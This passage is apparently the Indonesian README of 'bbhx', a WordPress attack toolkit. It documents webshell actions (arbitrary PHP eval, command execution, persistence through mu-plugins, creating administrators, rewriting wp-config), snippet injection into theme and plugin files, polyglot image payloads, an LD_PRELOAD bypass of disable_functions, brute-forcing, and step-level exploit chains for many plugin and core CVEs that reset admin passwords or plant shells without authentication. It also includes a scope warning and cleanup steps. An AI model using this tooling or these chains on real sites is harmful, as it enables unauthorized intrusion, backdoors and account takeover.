  | `wpadmin` | `u`, `p`, `e`, `role` | bikin user via `wp_insert_user` → `{ok, id, user_login, user_email, roles}` |
  | `wpplugins` | – | `{ok, count, items:[{file, name, version, active}]}` |
  | `wpplugin` | `op`, `file` / `zip` | `op=activate\|deactivate\|delete` (`file` relatif thd `wp-content/plugins`) atau `upload` (`zip` base64) → `{ok, op, plugin/dir, active/files, warning?, note?}` |
  | `wpthemes` | – | `{ok, current, count, items:[{slug, name, version, active}]}` |
  | `wpposts` | `type`, `status`, `n`, `q` | `{ok, count, items:[{id, title, type, status, date, author, url}]}` |
  | `wppost` | `op`, `id`, `title`, `content`, `status`, `type`, `force` | `op=create\|update` → `{ok, id, url, ...}`; `delete` → `{ok, id, force}` |
  | `wpusers` | – | `{ok, count, items:[{id, login, email, roles, registered}]}` |
  | `wpuserdel` | `login` / `id`, `reassign` | `{ok, id, login, reassign}` (reassign kosong → konten ikut dihapus) |
  | `wpconfig` | – / `set`+`val` / `restore=1` | get: `{ok, path, writable, backup, table_prefix, defines}`; set: `{ok, key, action:replaced\|added, backup}`; restore: `{ok, restored_from}` |
  | `wpcli` | `c` | jalanin `wp`/`php wp-cli.phar --path=<ABSPATH> <args>` → `{ok, cmd, output}` |
  | `php` / `eval` | `c` | eval kode PHP (base64 atau mentah), output ditangkap, error → `[bbhx] eval error: ...` |
  | `persist` | `f` | copy payload ini ke path `f` (default `wp-content/mu-plugins/bbhx-persist.php`) — versi + kunci ikut kebawa |
  | `selfdestruct` | `confirm=1` | hapus file shell ini (tanpa `confirm=1` → error JSON) |
  | `cmd` | `c`, `cwd` | jalankan command → plain text (dipakai panel terminal) |
- **Upgrade**: `upgrade` nulis payload v4 (kunci baru) ke file shell sendiri lewat `write` → verify `shell_version=4`; fallback file `bbhx-<8hex>.php` di folder yang sama kalau in-place gagal. Bisa dari v1/v2/v3 (shell v1 tanpa `info` gak bisa di-upgrade lewat write). In-place nimpa file → kalau shell-nya file plugin, header plugin ikut hilang (gak muncul di `get_plugins`).
- **Plugin zip upload** (`bbhxshell/bbhxshell.php`): file PHP valid dengan header plugin `Plugin Name: BBHX Shell` / `Version: 2.0` + payload shell v4 (tanpa tag `<?php` kedua; kunci dari `shell_key()`).
- **Editor** (theme/plugin): snippet = `editor_inline_snippet()` (shell v4 tanpa `<?php`, diawali `if (isset($_GET['bbhx']) || isset($_POST['bbhx'])) { ... exit; }`), disisipkan `inject_snippet()` setelah `<?php` (setelah `declare(...)` kalau ada). Tetap jalan walau file aslinya punya guard `defined('ABSPATH') || exit;`; kalau file gak punya `<?php` sama sekali, snippet ditambahin sebagai blok `<?php ... ?>` di akhir.
- **Polyglot** (ActivityPub, GravityForms, WP Rocket): `ap_tail_code()` = `shell_code() . "\n?>\n"` ditempel di ekor gambar/asset (otomatis payload v4); prefix biner dibuang `ob_end_clean()` (best effort — kalau output buffering target mati, prefix bisa ikut ke output).
- **LD_PRELOAD blob**: `lib/shell-ldpreload.b64` (2632 char, `.so` x86_64 glibc ~14 KB gzip+base64, di-build dari `lib/shell-ldpreload.c` di WSL: `gcc -shared -fPIC -Os -s -Wl,--build-id=none`, `gzip -9 -n | base64 -w0`); `shell_code()` mengganti placeholder `__BBHX_LDP__` dengan blob itu (`shell_ldpreload_b64()`).
- **Shell lama (cache lama)**: shell v1 cuma `?bbhx=<command>`; shell v2 jalan untuk raw cmd + aksi v2 tapi `panel` tanpa kunci, `info` belum ada `shell_version`/`exec_engine`; shell v3 jalan untuk aksi v3 tapi `pcntl_exec`/`LD_PRELOAD` dan aksi WP lanjutan (`wpthemes`/`wpplugin`/`wpposts`/`wppost`/`wpusers`/`wpuserdel`/`wpconfig`) gagal jujur → `upgrade` atau pasang ulang `shell`/`exploit`.

---

## Output JSON (`--json`)

- Stdout cuma JSON valid; pesan debug (`--debug`) ke stderr.
- Key tergantung action, mis. `scan` → `tool`, `target`, `wp`, `plugins`, `themes` (per slug: `version`, `name`, `active`, `source` `page`/`probe`), `users`, `uploads`, `checks`, `vulns` (termasuk hit tema), `wp_file_manager`; `shell` → `target`, `shell`, `pe_upload`, `activitypub` (kalau jalur ActivityPub kepakai: `payload`, `port`, `rung`, `shell`, `comments`, `cached`), `gravityforms` / `wprocket` / `wp2shell` (kalau modulnya kepakai — `gravityforms`: `form`, `mode`, `name`, `shell` / `landed`; `wprocket`: `beacon_url`, `css`, `font`, `server`, `shell`, `executed`; `wp2shell`: `endpoint`, `prefix`, `admin_id`, `oembed_ids`, `user`, `admin_url`); `cmd` → `cmd`; `panel` → `panel` (`url`, `ok`); `info` → `shell_info`; `ls` → `ls` (`dir`, `parent`, `items`); `pull` → `pull` (`remote`, `local`, `bytes`); `push` → `push` (`local`, `remote`, `bytes`); `sql` → `sql` (`query`, `result`); `dump` → `dump` (`local`, `bytes`, `tables`); `wpadmin` → `wpadmin` (`id`, `user_login`, `user_pass`, `user_email`, `roles`, `url`); `wpusers` → `wpusers` (`count`, `items`); `wpuserdel` → `wpuserdel` (`id`, `login`, `reassign`); `wpplugins` → `wpplugins` (`count`, `items`); `wpplugin` → `wpplugin` (`op`, `plugin`/`dir`, `active`, `files`, ...); `wpthemes` → `wpthemes` (`current`, `count`, `items`); `wpposts` → `wpposts` (`count`, `items`); `wppost` → `wppost` (`id`, `url`/`force`, ...); `wpconfig` → `wpconfig` (`path`, `writable`, `backup`, `defines` / `key`, `action` / `restored_from`); `wpcli` → `wpcli` (`args`, `cmd`, `output`); `upgrade` → `upgrade` (`url`, `from`, `to`, `changed`, `in_place` / `old_url`); `ics` → `ics_version`, `ics_inject` (`key`, `marker`, `inject`), `ics_overwrite` (`key`, `print_button`); `auto`/`exploit` → `wp_version`, `auto_plan` (daftar vektor: `slug`, `version`, `cve`, `kind`, `method`, `enabled`), `auto` (`stages` [{`stage`, `status`, `detail`}], `secs`, `shell`, `ics_inject`, `dry_run` kalau `--dry-run`), `auto_cmd` (`cmd`, `code`, `output`), `ics_inject` (kalau plugin ICS terdeteksi/dipaksa); `panel` juga `key_required`; `shell` / `exploit` → `shell_info` juga kalau shell v2/v3/v4 (info singkat dari `?bbhx=info`; `shell` array dapat tambahan `key` + `sv`).
- `pe_upload` cuma muncul kalau jalur Elementor Forms kepakai: `{ "ext": "php", "status": "shell" | "found-noexec", "url": "...", "probes": 8790, "secs": 7.9 }`.
- Contoh:

```json
{
  "tool": { "name": "bbhx", "version": "3.6.1" },
  "target": "http://127.0.0.1:8080",
  "shell": {
    "url": "http://127.0.0.1:8080/wp-content/uploads/elementor/forms/6b35102e27264.php",
    "type": "pro-elements (CVE-2026-32475 form upload)",
    "user": null
  },
  "pe_upload": {
    "ext": "php",
    "status": "shell",
    "url": "http://127.0.0.1:8080/wp-content/uploads/elementor/forms/6b35102e27264.php",
    "probes": 8790,
    "secs": 7.9
  }
}
```

---

## State & file temp

Disimpan di temp dir sistem (`sys_get_temp_dir()`, di Windows biasanya `%TEMP%`):

| File | Isi |
|---|---|
| `bbhx_state_<md5(base_url)>.json` | Cache shell: `url`, `type`, `user`, `key` (kunci panel shell v3/v4), `sv` (versi shell, 4). |
| `bbhx_<md5(base_url)>.jar` | Cookie jar curl. |
| `bbhx_shell.php` | Payload webshell lokal yang diupload. |
| `bbhx_plugin.zip` | Zip plugin `bbhxshell` (buat plugin zip upload). |
| `bbhx_revslider.zip` | Zip `revslider/<shell>` (buat modul revslider). |
| `bbhx_ap_router.php` | Router payload server ActivityPub (di-serve `php -S` port 8080/80; di-rewrite tiap run). |
| `bbhx_ap_server.log` | Log stdout/stderr payload server ActivityPub. |

Mau ngulang dari nol (biar gak pakai cache shell / cookie lama):

```powershell
# Windows PowerShell
Remove-Item "$env:TEMP\bbhx_*" -Force
```

```bash
# Linux/macOS
rm -f /tmp/bbhx_*
```

---

## Batasan & catatan penting

- **Noisi / butuh izin**: tool ini upload webshell dan bisa eksekusi command. Jangan dipakai di luar scope.
- **Deteksi versi bisa salah**: versi plugin diambil dari `readme.txt` / file yang bisa diakses publik; kalau readme dihapus/dipalsukan, versi jadi `?` dan `vuln` cuma kasih hit "versi tidak diketahui".
- **Editor + loopback check**: sejak WP 4.9, nyimpen file PHP dari theme/plugin editor lewat file aktif memicu loopback request dari server ke dirinya sendiri. Di server normal cepat; kalau loopback diblokir/timeout, WP nge-rollback perubahan. Tool ini sengaja milih tema/plugin **non-aktif** dulu.
- **xmlrpc multicall di WP 7.2+**: begitu ada 1 login gagal dalam satu `system.multicall`, sisa percobaan di batch yang sama ikut dijawab gagal. Tool ini otomatis mendeteksi fault pertama lalu **retest kombinasi sisanya satu-satu** (1 combo per request), jadi brute tetap akurat (di WP lama cukup 1 request per 25 kombinasi).
- **Media upload `.php`** ditolak WP standar — makanya plugin zip / editor jadi jalur andalan setelah login.
- **wp-file-manager 8.x**: jalur elFinder unauth udah ditutup.
- **simple-file-list**: upload dir default `/wp-content/uploads/simple-file-list/`; kalau admin ganti setting-nya, modul gagal.
- **revslider**: hanya versi `< 3.0.96`; `3.0.96+` aman dari CVE-2014-9735.
- **wp-symposium**: versi `≤ 14.11` (fixed 14.12/15.1). Tool nyoba `server/php/index.php` lalu varian `mobile-files/server/php/index.php`.
- **pro-elements / elementor-pro (CVE-2026-32475)**:
  - Butuh **≤ 4.2.1**. Di 4.2.2+ (`return` → `continue`) trik file kosong udah gak ngefek; tool cuma ngasih peringatan + saran kredensial (kecuali `--pe-alt`).
  - Butuh halaman published yang punya **widget Form** + field **File Upload non-required**. Form required / form lain (Forminator, WPForms, dll) gak kepakai.
  - **Timing brute-force itu berat**: nama file `<uniqid>.php` gak bisa dikontrol, jadi ditebak lewat probe (default sampai 150k probe / 180 dtk). Di lab ~8 dtk; di target remote bisa 1–3 menit. Kalau gagal, naikkan `--pe-max` / `--pe-time` atau turunkan `--pe-conc`.
  - File shell **tinggal di server** (gak dihapus) — hapus manual lewat FTP/SSH kalau mau bersih.
  - Butuh `CURLStringFile` (PHP **8.1+**) buat part file kosong; kalau gak ada, modul skip dengan pesan jelas.
- **the-events-calendar (CVE-2026-78006/78159)**:
  - Butuh **≤ 6.17.3** buat jalur RCE-nya. `6.17.3.1+` = callable/gadget dibatasi (cuma `Closure` & callback `get_post dkk`), `6.17.4.1+` = guard ditambal beneran → modul warning + skip. (6.17.3.1–6.17.4 technically masih kena object-injection guard-bypass, tapi gak ada jalur eksekusi buat tool.)
  - Butuh **halaman event** (`tribe_events` single) yang **komentarnya aktif & ke-render** + option TEC `showComments` nyala + **theme classic** (V2 template yang `do_blocks()` atas HTML komentar). Block theme yang ngambil alih template event → rantai mati.
  - **Efek samping rantai A**: password **user ID 1–3 di-reset** ke password random (biar bisa login). Kalau situs punya beberapa admin di ID itu, password mereka ikut ganti — catet/balikin kalau perlu.
  - Delivery lewat **komentar** (bukan upload file) → komentar `bbhx-<token>` nempel di post event; hapus manual kalau mau bersih.
- **activitypub (CVE-2026-131965)**:
  - Butuh **payload server ke-reach target**: bbhx nyalain `php -S` di port 8080/80 di mesin bbhx — kalau target remote dan gak bisa balik ke mesin bbhx (NAT), pakai `--ap-url` ke server yang serve payload sama (atau jalanin bbhx di VPS yang satu jangkauan sama target).
  - Butuh **post yang komentarnya open** + plugin **aktif** (deteksi via readme = installed; nonaktif → block gak ke-render → rung gagal, kecuali cache lama masih ada).
  - **Ladder n** bisa makan waktu: worst case 8 rung × (komentar + 16 detik flood sleep). Target Linux/normal → rung 1 (n=251) langsung kena.
  - **Comment flood 15 detik** antar komentar (WP core) → rung ke-2+ butuh sleep.
  - File shell = **polyglot WebP+PHP**: output `cmd` bisa ke-prefix byte biner kalau output buffering target mati.
  - Versi < 8.0.0 di luar rentang CVE (cache udah ada sejak 5.6.0) — tool tetep nyoba + catatan jujur.
- **gravityforms (CVE-2026-19513)**:
  - Di **3.2.2+** `.php`/`.phtml`/`.php7`/`.php8`/`.svg` **ditolak** `wp_check_filetype()` kecuali site nambah `upload_mimes`; yang bisa mendarat cuma ekstensi mimes WP (polyglot image) — file ke-upload tapi **bukan shell**. Tool lapor jujur, gak ngaku sukses.
  - Butuh halaman berisi form GF + field **File Upload**; jalur async butuh `multipleFiles=true` (plupload `data-settings`), form single lewat sync submit. Field required lain diisi dummy heuristic; kalau form butuh login / validasi khusus, submit bisa ditolak.
  - URL hasil sync diprobe di `<y>/<m>/` (bulan ini/−1/+1) dengan counter `1`/`2`; kalau upload dir di-alias atau nama file diubah plugin, modul gagal nemu.
  - Efek samping: 1 entry GF + file polyglot nempel di `uploads/gravity_forms/`.
- **wp-rocket (CVE-2026-125812)**:
  - Butuh **payload server TLS ke-reach target**: bbhx nyalain `stream_socket_server('ssl://...')` port 443 → 8080 → 80 dengan **cert self-signed**. Target dengan `https_ssl_verify` ketat bisa nolak → pakai `--wpr-url` ke server HTTPS dengan cert valid.
  - Butuh option `auto_preload_fonts` + `host_fonts_locally` ON dan halaman cacheable yang ngeluarin `rocket_beacon_data`. Homepage yang di-cache WPR sebelum row beacon ada → link gak muncul → **purge cache dulu / rerun**. Kalau semua URL cacheable udah punya row beacon, beacon gak disuntik lagi.
  - `--wpr-url` = base server manual; server harus serve `/p.css` (CSS dengan `url(https://<host>/<shell>)`) + `/<shell>` (payload PHP) lewat HTTPS.
  - Efek samping: row `wp_wpr_preload_fonts` per (url,is_mobile) + file cache di `wp-content/cache/fonts/<blogid>/google-fonts/{css,fonts}/` (termasuk shell `.php`).
- **locateandfilter (CVE-2026-116625)**:
  - **Linux-only**: `preview.php` pakai `explode('/wp-content/', dirname(__FILE__))`; di Windows gagal → modul skip dengan warning jujur. Di Linux, plugin harus aktif + partial bisa diakses langsung + uploads writable.
  - Path uploads relatif diambil dari URL uploads recon (`laf_uploads_rel`): default `wp-content/uploads/`, dukung subdir `/blog`. Kalau uploads di-relocate lewat konstan `UPLOADS`/CDN sampai URL-nya beda jauh, path relatif yang ditulis bisa meleset → verifikasi `?bbhx=echo BBHX_OK` gagal (jujur).
  - Efek samping: `wp-content/uploads/locateandfilter-cache/cache-preview.json` ketimpa (marker + payload) dan shell di `wp-content/uploads/<shell>`.
- **wp2shell — WordPress core 6.9.0–6.9.4 / 7.0.0–7.0.1 (CVE-2026-63030 + CVE-2026-60137)**:
  - Butuh **MySQL/MariaDB** + object cache non-persistent + REST batch endpoint terbuka + minimal 1 post/page published (oEmbed lokal). SQLite / persistent cache / WAF → oracle gagal → modul lapor jujur, gak maksa.
  - **Efek samping permanen**: 4 post `oembed_cache` (post_name = `md5(url#token . serialize(attrs))`) + 1 post `customize_changeset` + 1 akun administrator `wp_svc_<8hex>` (email `<user>@bbhx.local`, password random). Password ditampilin di output run — catat kalau butuh login manual.
  - Kalau `201` dari nested batch gak kebaca (re-entry `die()`), konfirmasi lewat `wp_login()`; kalau dua-duanya gagal → warning, gak ngaku admin dibuat.
  - Di luar rentang versi (mis. 7.2, 6.9.5+, 7.0.2+) modul gak dipanggil; 6.8.0–6.8.5 cuma di-flag sebagai SQLi (belum ada jalur RCE tanpa batch desync).
  - Pretty permalink butuh rewrite `.htaccess`/nginx yang normal; kalau 404 → otomatis fallback ke `?rest_route=/batch/v1`.
- **Shell bisa ketinggalan di server** kalau verifikasi gagal (mis. zip revslider udah ekstrak tapi koneksi putus) — selalu bersih-bersih manual setelah tes.
- **Kunci panel shell v3/v4 (`k`) bukan autentikasi kuat**: kuncinya cuma penghalang akses panel di browser (tanpa `k` → 403) dan tersimpan di isi file payload; raw command (`?bbhx=<cmd>`) dan aksi lain tetap terbuka tanpa kunci (setara dengan punya akses ke shell-nya). Pakai `selfdestruct&confirm=1` / hapus file kalau udah selesai.
- **Bypass `disable_functions`**:
  - **pcntl_exec**: butuh ekstensi `pcntl` (biasanya cuma PHP CLI / FPM di Linux; gak ada di Windows) dan `pcntl_fork`/`pcntl_exec`/`pcntl_waitpid` gak di-disable; output diambil lewat file temp `.bbhx-<hex>.out` di `sys_get_temp_dir()`.
  - **FFI**: butuh ekstensi `ffi` aktif dan `ffi.enable` bukan `false`/`0`/`off`; **COM** cuma di Windows dengan `com_dotnet`.
  - **LD_PRELOAD**: Linux x86_64 glibc, `mail()`/`error_log()` + `putenv()` tidak di-disable, zlib (`gzuncompress`) ada, dan `sendmail_path` nunjuk binary yang beneran ada (umum di shared hosting/cPanel); kalau gak ada file output → dianggap gagal (jujur). Di mesin tes Windows ini `ld_preload`/`pcntl`/`ffi`/`com` gak tersedia → jalur ini baru dites: `.so` via `LD_PRELOAD` langsung di WSL + roundtrip blob; trigger `mail()` PHP end-to-end belum.
  - Kalau semua engine gak tersedia → pesan jujur `[bbhx] semua exec function disabled (...)`. Di mesin tes ekstensi `ffi`/`com`/`pcntl` gak ada → jalur ini baru dites lewat review + fallback `proc_open`/`shell_exec`.
- **`wpplugin delete`** menghapus langsung (`bbhx_s_rrm`) setelah deactivate, bukan lewat `delete_plugins()` WP (yang butuh filesystem credentials/nonce) — validasi realpath di dalam `WP_PLUGIN_DIR`; **`wpplugin upload`** butuh `ZipArchive` atau `WP_Filesystem`+`unzip_file()`; zip dengan path aneh/`..`/absolute di-skip.
- **`wpconfig --set`** nulis ulang `wp-config.php` pakai regex `define('KEY', ...)` (gaya kutip apa pun) / sisip sebelum komentar `stop editing`; backup `.bbhx-bak` cuma sekali (set kedua gak nimpa backup asli) sampai `--restore`; kalau file read-only / gak writable → error jujur. `--restore` mengembalikan file backup lalu menghapus `.bbhx-bak`.
- **`upgrade` in-place** nimpa file shell sendiri: kalau shell-nya file plugin (`bbhxshell.php`), header `Plugin Name` ikut hilang → plugin gak lagi terdaftar di `get_plugins`/wp-admin, tapi shell tetap jalan lewat URL. `upgrade --force` bikin kunci panel baru (kunci lama langsung 403).
- **`brute` tanpa `-P`** pakai daftar password umum bawaan; tanpa `-U` pakai user `admin`.
- **JSON mode**: kalau `shell` / `exploit` gagal total, tool langsung exit 1 tanpa output JSON (record `shell: null` gak sempat dicetak). Kalau sukses, stdout cuma JSON valid.

---

## Bersih-bersih setelah pentest

- Uninstall plugin `bbhxshell` (atau hapus folder `wp-content/plugins/bbhxshell/`).
- Shell v4: kalau sempat `persist` → hapus `wp-content/mu-plugins/bbhx-persist.php` (atau path custom yang dipakai; payload persist = salinan shell v4, kunci ikut); kalau sempat `selfdestruct&confirm=1` file shell aslinya udah kehapus; kalau `upgrade` fallback bikin file `bbhx-<8hex>.php` di folder shell lama — cek folder itu. Sisa temp LD_PRELOAD (`.bbhx-*.so`/`.bbhx-*.out`) dihapus otomatis setelah eksekusi; kalau crash bisa nyangkut di temp dir.
- Kalau sempat `wpadmin` → hapus user `bbhx_<6hex>` (atau `--wp-user`) lewat `wpuserdel --wp-user LOGIN --reassign 1` / wp-admin → Users / `wp user delete`; kalau `dump` → hapus file `.sql` lokal. Jejak aksi WP lain: plugin/folder hasil `wpplugin upload` (`wp-content/plugins/<dir>`), post/page hasil `wppost create`, theme/plugin yang diubah — cek `wpplugins`/`wpposts`; `wpconfig` → kalau masih ada `wp-config.php.bbhx-bak`, balikin via `wpconfig --restore` (atau hapus backup kalau perubahan sengaja dipertahankan).
- Kalau sempat lewat editor: balikin file yang diedit (hapus blok `if (isset($_GET['bbhx']) || isset($_POST['bbhx'])) { ... }` di awal file setelah `<?php` — sistematisnya: cari `BBHX_SELF` / `bbhx_s_exec` / `BBHX_KEY`).
- Hapus file shell di:
  - `wp-content/uploads/` (kalau lewat REST/async upload)
  - `wp-content/plugins/wp-file-manager/lib/files/bbhx.php` (plus subfolder `bbhx` kalau kebikin)
  - `wp-content/uploads/simple-file-list/bbhx*.php` (dan `bbhx*.png` kalau ada yang gagal di-rename)
  - `wp-content/plugins/revslider/temp/update_extract/` (isinya `<shell>.php` + `revslider.zip`)
  - `wp-content/plugins/wp-symposium/server/php/bbhx*/` (atau `<docroot>/bbhx*/` kalau shell mendarat di root web)
  - `wp-content/uploads/elementor/forms/*.php` (hasil exploit PRO Elements / Elementor Pro; folder + `index.php`/`.htaccess`-nya biarin aja kalau formnya masih dipakai)
  - `wp-content/uploads/forminator/<form_id>_<hash>/uploads/*.php` + file dummy `*.png` (hasil exploit Forminator; di WordPress asli file ini juga muncul sebagai attachment Media, hapus lewat Media Library / `wp post delete <id> --force` biar bersih)
  - `wp-content/<shell>.php` (hasil traversal Ninja Forms File Uploads ≤ 3.3.24) atau `wp-content/uploads/ninja-forms/tmp/<shell>.pht` / `.phtml` / `.php` + folder `wp-content/uploads/ninja-forms/` (hasil NFU ≤ 3.3.26; kalau folder tmp gak dipakai form lain, hapus aja sekalian, tapi `.htaccess`-nya dibikin ulang plugin kalo upload lagi)
- Modul wp2shell (core): (a) **akun admin `wp_svc_<8hex>`** — `wp user delete <login> --reassign=1` / wp-admin → Users; (b) **4 post `oembed_cache`** hasil seed (`post_type='oembed_cache'`, `post_name` = md5 key) + **1 post `customize_changeset`** (`post_type='customize_changeset'`, `post_status='future'`) — `DELETE FROM wp_posts WHERE ID IN (...)` + `wp_postmeta` (atau via `wp post delete <id> --force`); (c) shell `wp-content/plugins/bbhxshell/bbhxshell.php` (kalau lanjut plugin zip) — hapus folder plugin seperti biasa.
- Akun admin yang dibikin modul ACF Extended (`bbhx_<6hex>`, role administrator): hapus lewat `php wp-cli.phar user delete <login>` atau wp-admin → Users (plus konten yang sempat dibuat akun itu kalau ada).
- Modul The Events Calendar: (a) **password admin ID 1–3 ke-reset** (rantai A) — balikin kalau perlu; (b) **komentar `bbhx-<token>`** nempel di post event yang dipake delivery — hapus lewat `wp comment delete <id> --force` / Comments di wp-admin kalau mau bersih.
- Modul ActivityPub: (a) **komentar `bbhx-ap*`** nempel di post yang dipake delivery — hapus lewat `wp comment delete <id> --force`; (b) **file cache** `wp-content/uploads/activitypub/emoji/<host>/*.php` (+ foldernya kalau kosong); (c) **proses payload server** (`php -S` port 80/8080) — kadang nyangkut sebagai orphan setelah run (serve payload sama; `taskkill` kalau ganggu); (d) temp `bbhx_ap_router.php` / `bbhx_ap_server.log` (dihapus pas stop; orphan bisa ninggalin).
- Modul Gravity Forms: (a) **entry GF** yang kebikin tiap submit rung — hapus lewat wp-admin → Forms → Entries / `wp post delete` (form entry post type `gf_entry`) atau kosongkan `wp_gf_entry`; (b) **file polyglot** di `wp-content/uploads/gravity_forms/<form>-<hash>/tmp/` (async) atau `<y>/<m>/<nama>.*` (sync) — hapus file `bbhx*` / `gf_*` yang lo upload.
- Modul WP Rocket: (a) **row beacon** di tabel `wp_wpr_preload_fonts` — `DELETE FROM wp_wpr_preload_fonts WHERE url LIKE '%<target>%'` (atau semua kalau lab); (b) **file cache** `wp-content/cache/fonts/<blogid>/google-fonts/fonts/<shell>` + CSS hasil rewrite di `.../css/`; (c) purge cache halaman (hapus `wp-content/cache/wp-rocket/<host>/`) biar link beacon/rewrite ilang; (d) cert/key temp `bbhx_wpr_cert.pem`/`bbhx_wpr_key.pem` + script `bbhx_wpr_server_*.php` (dihapus pas stop; orphan bisa ninggalin).
- Modul LocateAndFilter: (a) **cache marker** `wp-content/uploads/locateandfilter-cache/cache-preview.json` ketimpa payload — hapus file/foldernya kalau gak dipakai; (b) **shell** `wp-content/uploads/<shell>` — hapus setelah tes.
- Modul ICS Calendar (action `ics`): (a) opsi `r34ics_ajax_args_<hex>` bisa ketimpa argumen attacker — load ulang halaman berisi shortcode (render ulang nyimpen args asli) atau `wp option delete r34ics_ajax_args_<hex>`; (b) `r34ics_feed_urls` bisa berisi URL feed attacker — `wp option delete r34ics_feed_urls` (kalau kalender masih perlu, render ulang halaman); (c) page cache (kalau ada) yang nyimpen HTML sebelum render ulang — purge.
- Hapus state/cookie lokal: `Remove-Item "$env:TEMP\bbhx_*" -Force`.

---

## Edit DB vuln

DB bawaan ada di fungsi `vuln_db()` dalam `lib/recon.php` — formatnya array:

```php
'core' => [
    ['max' => '4.7.1', 'title' => '...', 'cve' => 'CVE-2017-5487', 'type' => '...'],
],
'plugins' => [
    ['slug' => 'wp-file-manager', 'max' => '6.8', 'title' => '...', 'cve' => 'CVE-2020-25213', 'type' => 'Upload -> RCE'],
],
'themes' => [
    ['slug' => 'flozen-theme', 'max' => '1.5.0', 'title' => '...', 'cve' => 'CVE-2025-49071', 'type' => 'Upload -> RCE'],
],
'stack' => [
    'core'   => [['id' => 'CVE-2026-87902', 'min' => '4.7.0', 'branches' => ['7.1' => '7.1.2', '7.0' => '7.0.6', ...], 'title' => '...', 'cve' => '...', 'type' => '...']],
    'php'    => [['id' => 'CVE-2026-109618', 'min' => '5.4.0', 'branches' => ['8.3' => '8.3.36', ...], 'eol_below' => '8.2', ...]],
    'server' => [['id' => 'CVE-2026-123007', 'product' => 'nginx', 'min' => '1.9.5', 'branches' => ['1.30' => '1.30.7'], 'max_vuln' => '1.31.8', ...]],
],
```

Entri cocok kalau versi terdeteksi `<= max` (`version_compare`); opsional `min` (cocok kalau `ver >= min`). Khusus `stack` (lane core/PHP/server) aturannya per cabang: `branches[branch]` = versi fixed pertama di cabang itu (rentan kalau `ver < fixed`); cabang yang gak ada di map dicek ke `max_vuln` (`ver <= max_vuln` = rentan, cabang lebih baru dianggap aman); `eol_below` = cabang di bawah itu EOL (dianggap rentan, ditandai `eol` — backport cuma di paket distro); `unknown_at` = daftar versi yang gak bisa diputuskan dari nomor doang (butuh BUILD/manual, jadi `[?]`). Server yang versinya disembunyikan (`Server: nginx` tanpa nomor) tetap dapat hit `[?]` berisi daftar advisory komponen itu. `stack_hits()` dipakai `print_stack()`, action `stack`, `scan`, `vuln`. Daftar plugin yang di-probe (selain yang kelihatan di HTML) ada di `probe_plugin_slugs()`; file penanda plugin ada di `probe_plugin_statics()` (statis: readme / changelog / license / release_log) dan `probe_plugin_files()` (file utama `.php`, cuma dihitung kalau code 200). **Tema** (`'themes'`): `vuln_hits($plugins, $wpVersion, $themes)` cocokin `$themes[slug]['version']`; slug yang di-probe walau gak muncul di HTML ada di `probe_theme_slugs()` (versi + nama dari `/wp-content/themes/<slug>/style.css`); versi tema null → dianggap hit dengan flag `unknown_version` (tetap dicoba `auto`).

Isi bawaan **v3.6.0**:

| Target | Versi rentan | CVE | Keterangan |
|---|---|---|---|
| WordPress core | ≤ 4.7.1 | CVE-2017-5487 | REST API content injection |
| WordPress core | 6.8.0 – 6.8.5 | CVE-2026-60137 | SQLi `author__not_in` lewat `author_exclude` (SQLi doang; belum ada jalur RCE tanpa batch desync) |
| WordPress core (`wp2shell`) | 6.9.0 – 6.9.4 | CVE-2026-63030 + CVE-2026-60137 | REST batch route confusion + SQLi `author__not_in` → bikin administrator unauth (fixed 6.9.5) |
| WordPress core (`wp2shell`) | 7.0.0 – 7.0.1 | CVE-2026-63030 + CVE-2026-60137 | sama (fixed 7.0.2) |
| `wp-file-manager` | ≤ 6.8 | CVE-2020-25213 | elFinder unauth upload |
| `simple-file-list` | ≤ 4.2.2 | CVE-2020-36847 | upload `.png` → rename `.php`, unauth |
| `revslider` | ≤ 3.0.95 | CVE-2014-9735 | `update_plugin` zip upload, unauth |
| `wp-symposium` | ≤ 14.11 | CVE-2014-10021 | `UploadHandler` unauth upload |
| `pro-elements` | ≤ 4.2.1 | CVE-2026-32475 | Elementor Form File Upload: file kosong di index 0 bikin validasi `return` → upload `.php` unauth |
| `elementor-pro` | ≤ 4.2.1 | CVE-2026-32475 | sama (plugin Elementor Pro asli) |
| `forminator` | ≤ 1.56.1 | CVE-2026-15748 | Forminator custom form: forged Select record → upload `.php` unauth |
| `ninja-forms-uploads` | ≤ 3.3.26 | CVE-2026-0740 | Ninja Forms File Uploads: POST temp-name (`image_jpg`) dipakai mentah → traversal `.php` (≤ 3.3.24) / `.pht` di tmp (≤ 3.3.26) unauth |
| `acf-extended` | 0.9.0.5 – 0.9.1.1 | CVE-2025-13486 | `form[render]` callable di `prepare_form()` → `call_user_func_array(wp_insert_user)` = bikin admin unauth (butuh halaman form ACF buat nonce) |
| `the-events-calendar` | ≤ 6.17.3 | CVE-2026-78006 / 78159 | komentar event → block `wp:legacy-widget` → gadget `Lazy_Post_Collection` (`array_map(callback,ids)`) / callable `classes` map → `wp_update_user` reset admin unauth (butuh halaman event + komentar aktif + V2 template) |
| `activitypub` | ≤ 9.4.3 | CVE-2026-131965 | komentar block `wp:activitypub/emoji` → remote media cache nyimpan file `.php` (Content-Disposition + rename `.webp` 256 char gagal) — butuh payload server ke-reach target |
| `gravityforms` | ≤ 3.2.1 (19513+118130) / ≤ 3.2.2 (121566) | CVE-2026-19513, CVE-2026-121566, CVE-2026-118130 | **upload_tmp_file (118130)**: field File Upload hidden + allow-list segmen kosong (`jpg,`) → sync multipart nama mentah `bbhx.php?.` → `.php` di `uploads/gravity_forms/<form>-<wp_hash>/tmp/` = RCE (langsung dieksekusi). form File Upload biasa: async multifile (`gf_page` + nonce `data-settings`) / sync submit nulis file polyglot ke `uploads/gravity_forms/<form>-<wp_hash>/` dgn nama asli; `.php` cuma mendarat kalau gate mimes lolos. **copy_post_image (121566)**: field post_image → `create_post`→`media_handle_upload`→`copy_post_image` nge-copy `.php` ke `uploads/<Y>/<M>/` (tanpa validasi ekstensi) = RCE; oracle `wp_hash()` admin-ajax + REST v1 default key. |
| `wp-rocket` | ≤ 3.24.1 | CVE-2026-125812 | beacon `rocket_beacon` → Host Fonts Locally download CSS/font attacker → tulis `cache/fonts/<blogid>/google-fonts/fonts/<shell>` = RCE unauth (butuh payload server TLS ke-reach target) |
| `locateandfilter` | ≤ 1.7.1 | CVE-2026-116625 | preview partial (`locate-anything-marker-symbol`) + admin-ajax `getMarkers` (nopriv) → marker PHP masuk `uploads/locateandfilter-cache/cache-preview.json` → `include` = RCE unauth 2 POST (Linux) |
